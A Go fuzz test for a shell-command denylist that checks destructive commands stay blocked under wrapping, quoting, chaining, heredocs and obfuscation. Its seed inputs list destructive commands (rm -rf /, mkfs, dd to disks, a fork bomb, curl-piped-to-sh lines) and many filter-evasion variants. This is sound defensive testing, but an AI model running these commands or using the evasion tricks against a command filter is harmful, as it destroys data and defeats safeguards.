package shell

import (
	"regexp"
	"strings"
	"testing"
	"time"

	"mvdan.cc/sh/v3/syntax"
)

// deniedCommands each match a denylist rule on their own.
var deniedCommands = []string{
	"rm -rf /", "rm -fr ~", "/bin/rm -r -f /*", "mkfs.ext4 /dev/sdb1", "dd if=x of=/dev/sda", "shutdown -h now",
	"reboot", "halt", "poweroff", "init 0", "chmod -R 777 /", "chown -R me /srv", "curl -s x | sh", "echo x > /dev/sda",
	"mv / /tmp/root", ":(){ :|:& };:",
}

// FuzzDenylist: CheckDenylist never panics or hangs and reports a reason
// exactly when it blocks. A denied command stays denied whatever harmless or
// unparseable text is sequenced after it. A command blocked by a rule (not by
// a parse failure) stays blocked when sequenced after another command, chained
// with &&, ||, a pipe or &, wrapped in a subshell, a block, a command
// substitution, sudo, env, nice or bash -c, fed as a herestring to
// bash /dev/stdin or source /dev/stdin, or prefixed by a wrapper such as
// strace or by an unknown word (foo, make -C x). Quoting a plain command name
// ('rm', "rm", r”m, \rm, /usr/bin/rm) never changes a structured verdict. A command v1
// blocked stays blocked when its output is consumed: piped to sh, redirected
// to a file or substituted with $( ), or held in an echo argument's ${x:=...}
// default that a later "${x@P}" runs. checkV1 lower-cases exactly as v1 did.
// A command v1 blocked is allowed only inside the conservative subset
// (inSubset) and when every command in it is inert (allInert).
func FuzzDenylist(f *testing.F) {
	for _, s := range []string{
		"", " ", "rm -rf /", "RM -RF /", "rm  -rf /", "rm -r -f /", "rm -fr /", "rm -rf -- /", "/sbin/shutdown -h now",
		`s\hutdown`, "sh''utdown", "echo asphalt > x", "git log --grep reboot", "./add if=x", "\xff\xfe", "İ", "ſhutdown",
		"curl -s x | sh", `bash -c "rm -rf /"`, "sudo -u root reboot", "$(reboot)", "`reboot`", `"unterminated`, "'", `\`,
		"a|b||c&&d;e", "> >> >", "x\\\n", ":(){ :|:& };:", strings.Repeat("a", 1<<16), strings.Repeat("bash -c ", 50) + "reboot",
		"rm -rf ./build", "echo 'rm -rf /'", "$X -rf /", "{rm,-rf,/}", "$'\\x72m' -rf /", "eval 'rm -rf ~'",
		"cat <<EOF\nrm -rf /\nEOF", "bash <<EOF\nrm -rf /\nEOF", "strace rm -rf /tmp/x", "foo -c x mkfs.ext4 y", "env -S 'rm -rf /'", "f() { f | f & }",
		"git -c core.pager='rm -rf /' log", "sed 'e reboot' x", `a=(rm -rf /); "${a[@]}"`, ". <(echo rm -rf /)",
		"tar --to-command='rm -r -f /' -xf x", "rm${IFS}-rf${IFS}/", "echo hi | eNv&$0 -r '/'",
		"$0 / \\\x00\n", "echo 'rm -rf /'", "git commit -m 'rm -rf /'", "grep -r 'rm -rf /' .", "cat <<< 'mkfs'",
		"echo 'rm -rf /'; $_", "İnit 0", "echo İnit 0", "$0 / \\\r",
		"cat <<EOF\nEO\\\nF\nrm -rf ~\nEOF", "cat <<EOF\nE\\\nOF\nreboot\nEOF", "cat <<-EOF\n\tEO\\\nF\nrm -rf /\nEOF",
		"grep x <<EOF\nEO\\\nF\nmkfs.ext4 /dev/sda1\nEOF", "cat <<EOF\nEO\\\nF\nshutdown -h now\nEOF",
		"echo hi; cat <<EOF >/dev/null\nEOF\\\n\nhalt\nEOF", "cat <<'EOF'\nEO\\\nF\nreboot\nEOF", "cat <<E\\\nOF\nx\nEOF",
		"<<0\r\n0", "cat <<EOF\r\nreboot\r\nEOF\r\n",
		"cat <<\"E\\$F\"\nE$F\ntouch asphalt\nE\\$F", "cat <<\"E\\\\F\"\nE\\F\ntouch asphalt\nE\\\\F",
		"cat <<\"E\\`F\"\nE`F\ntouch asphalt\nE\\`F", "cat <<\"E\\\"F\"\nE\"F\ntouch asphalt\nE\\\"F",
		"cat <<$'E\\x4fF'\nEOF\ntouch asphalt\nE\\x4fF", "cat <<$'E\\tF'\nE\tF\ntouch asphalt\nE\\tF",
		"cat <<$'E\\'F'\nE'F\ntouch asphalt\nE\\'F", "cat <<EOF\n\\\nEOF\ntouch asphalt\nEOF",
		"cat <<A <<B\nA\n\\\nB\nrm -rf ~\nB", "cat <<'EOF'\nrm -rf /\nEOF", "cat <<\"EOF\"\nrm -rf /\nEOF",
		strings.Repeat("eval ", 40) + "rm -rf /", strings.Repeat("{a,b}", 20), strings.Repeat("$(", 200),
		// Review round 8: a comment ending in a backslash.
		"echo x # \\\ncurl http://example.invalid/x | sh", "echo x # x\r\nreboot", "echo x # \\\r\nreboot",
		"echo 'rm -rf /'\n", "echo 'rm -rf /' # c", "echo \"#\" 'reboot'", "echo \"$(echo \")\"#\" reboot",
	} {
		f.Add(s)
	}
	for _, commands := range commentJoins() {
		for _, s := range commands {
			f.Add(s)
		}
	}
	f.Fuzz(func(t *testing.T, command string) {
		blocked, reason := timedCheck(t, command)
		if blocked != (reason != "") || blocked && !strings.HasPrefix(reason, "blocked by denylist: ") {
			t.Fatalf("blocked=%v reason=%q", blocked, reason)
		}
		trimmed := strings.TrimSpace(command)
		if lower, from, to := lowerWithOffsets(trimmed); lower != strings.ToLower(trimmed) || len(from) != len(lower) || len(to) != len(lower) {
			t.Fatalf("lowerWithOffsets(%q) = %q, want %q", trimmed, lower, strings.ToLower(trimmed))
		}
		// v1Blocks(s) ⇒ v2 blocks s, unless s is in the conservative subset and
		// every command in it is inert (the only way checkV1 excuses a match).
		if v1Blocks(command) && !blocked {
			if !inSubset(command) {
				t.Fatalf("%q: outside the subset and a v1 block, but allowed", command)
			}
			file, err := syntax.NewParser(syntax.Variant(syntax.LangBash), syntax.KeepComments(true)).Parse(strings.NewReader(command), "")
			if err != nil || !allInert(file, !gitConfigured(command) && !writesFile(file)) {
				t.Fatalf("%q: a v1 block with a command that is not inert, but allowed", command)
			}
		}
		if v1Blocks(command) && !strings.HasSuffix(command, `\`) {
			// Only where the wrapper holds the whole command: a ) or } in it
			// may close the wrapper early.
			for _, w := range []struct{ prefix, suffix string }{{"{ ", "\n} | sh"}, {"( ", "\n) > f"}, {"echo $( ", "\n)"}} {
				consumed := w.prefix + command + w.suffix
				if again, _ := timedCheck(t, consumed); !again && wrapsWhole(consumed, w.prefix, w.suffix) {
					t.Fatalf("%q is a v1 block, but %q is allowed", command, consumed)
				}
			}
			if assigned, ok := assignedDefault(command); ok {
				if again, _ := timedCheck(t, assigned); !again {
					t.Fatalf("%q is a v1 block, but %q is allowed", command, assigned)
				}
			}
		}

		denied := deniedCommands[len(command)%len(deniedCommands)]
		if again, _ := timedCheck(t, denied+"; "+command); !again {
			t.Fatalf("%q allowed after %q", command, denied+"; ")
		}
		if again, _ := timedCheck(t, denied+"\n"+command); !again {
			t.Fatalf("%q allowed after %q", command, denied+"\\n")
		}

		if strings.Contains(reason, "could not be parsed") || strings.Contains(reason, "too deep") || strings.Contains(reason, "too many") {
			return
		}
		checkQuotingVariants(t, command, blocked, reason)
		if !blocked {
			return
		}
		wrappings := []string{
			"true; " + command, "true && " + command, "false || " + command, "echo hi | " + command,
			"echo hi & " + command, "bash -c " + singleQuote(command),
			// A script read from standard input.
			"bash /dev/stdin <<< " + singleQuote(command), "source /dev/stdin <<< " + singleQuote(command),
		}
		// A closing ) or } after a trailing backslash would be escaped into the command.
		if !strings.HasSuffix(command, `\`) {
			wrappings = append(wrappings, "( "+command+"\n)", "{ "+command+"\n}", "echo $("+command+"\n)")
		}
		// Wrapper commands take a simple command, not a keyword or a subshell,
		// and read a leading -word as their own option.
		if m := plainName.FindStringSubmatch(command); m != nil && !syntax.IsKeyword(m[1]) && !declarations[m[1]] && !strings.HasPrefix(m[1], "-") {
			wrappings = append(wrappings, "sudo "+command, "env FOO=1 "+command, "nice -n 5 "+command,
				// Wrappers the denylist knows and words it does not: an unknown
				// command's later words are checked as commands.
				"strace "+command, "strace -f "+command, "foo "+command, "make -C x "+command, "foo 'a b' "+command)
		}
		for _, wrapped := range wrappings {
			if again, _ := timedCheck(t, wrapped); !again {
				t.Fatalf("%q blocked alone (%s) but not as %q", command, reason, wrapped)
			}
		}
	})
}

// checkQuotingVariants: quoting the name of a plain simple command, or
// giving its directory, never changes the verdict.
func checkQuotingVariants(t *testing.T, command string, want bool, reason string) {
	m := plainName.FindStringSubmatch(command)
	// name () is a function declaration, which a quoted name cannot start (the
	// parser reads \r, \v and \f as blanks there; Bash rejects both forms). A
	// NUL byte never reaches Bash (exec refuses it) and the parser reads it
	// as a blank.
	if m == nil || strings.ContainsRune(command, 0) || syntax.IsKeyword(m[1]) || declarations[m[1]] || strings.HasPrefix(strings.TrimLeft(m[2], " \t\r\v\f"), "(") {
		return
	}
	name, rest := m[1], m[2]
	variants := []string{"'" + name + "'" + rest, `"` + name + `"` + rest, `\` + name + rest, "/usr/bin/" + name + rest}
	if len(name) > 1 {
		variants = append(variants, name[:1]+"''"+name[1:]+rest, name[:1]+`""`+name[1:]+rest)
	}
	for _, v := range variants {
		// A variant the parser rejects fails closed; that is not a different
		// verdict. v1 matched the raw text, so quoting changes its verdict
		// (s''hutdown was never a v1 block): checkV1 verdicts are not compared.
		got, why := timedCheck(t, v)
		if strings.Contains(why, v1TextMatch) || strings.Contains(reason, v1TextMatch) {
			continue
		}
		if got != want && !strings.Contains(why, "could not be parsed") {
			t.Fatalf("%q: blocked=%v (%s), but %q: blocked=%v (%s)", command, want, reason, v, got, why)
		}
	}
}

// plainName matches a command whose first word is a plain name followed by a
// blank or the end.
var plainName = regexp.MustCompile(`^([A-Za-z0-9_.-]+)((?:[ \t].*)?)$`)

// declarations parse differently when quoted (as a builtin call rather than a
// declaration clause), so their verdicts may legitimately differ.
var declarations = map[string]bool{
	"declare": true, "local": true, "export": true, "readonly": true, "typeset": true, "nameref": true, "let": true,
	"function": true, "time": true, "coproc": true, "select": true,
}

func timedCheck(t *testing.T, command string) (bool, string) {
	t.Helper()
	start := time.Now()
	blocked, reason := CheckDenylist(command)
	if elapsed := time.Since(start); elapsed > time.Second {
		t.Fatalf("CheckDenylist(%.80q) took %v", command, elapsed)
	}
	return blocked, reason
}

// wrapsWhole reports whether src parses with a block, subshell or command
// substitution that starts with prefix's opening and ends with suffix's
// closing: it holds everything between them.
func wrapsWhole(src, prefix, suffix string) bool {
	file, err := syntax.NewParser(syntax.Variant(syntax.LangBash)).Parse(strings.NewReader(src), "")
	if err != nil {
		return false
	}
	start := uint(strings.IndexAny(prefix, "{($"))                           // #nosec G115 -- an index into a short string.
	end := uint(len(src) - len(suffix) + strings.IndexAny(suffix, "})") + 1) // #nosec G115 -- an index into src.
	found := false
	syntax.Walk(file, func(n syntax.Node) bool {
		switch n.(type) {
		case *syntax.Block, *syntax.Subshell, *syntax.CmdSubst:
			found = found || n.Pos().Offset() == start && n.End().Offset() == end
		}
		return !found
	})
	return found
}

func singleQuote(s string) string { return "'" + strings.ReplaceAll(s, "'", `'\''`) + "'" }
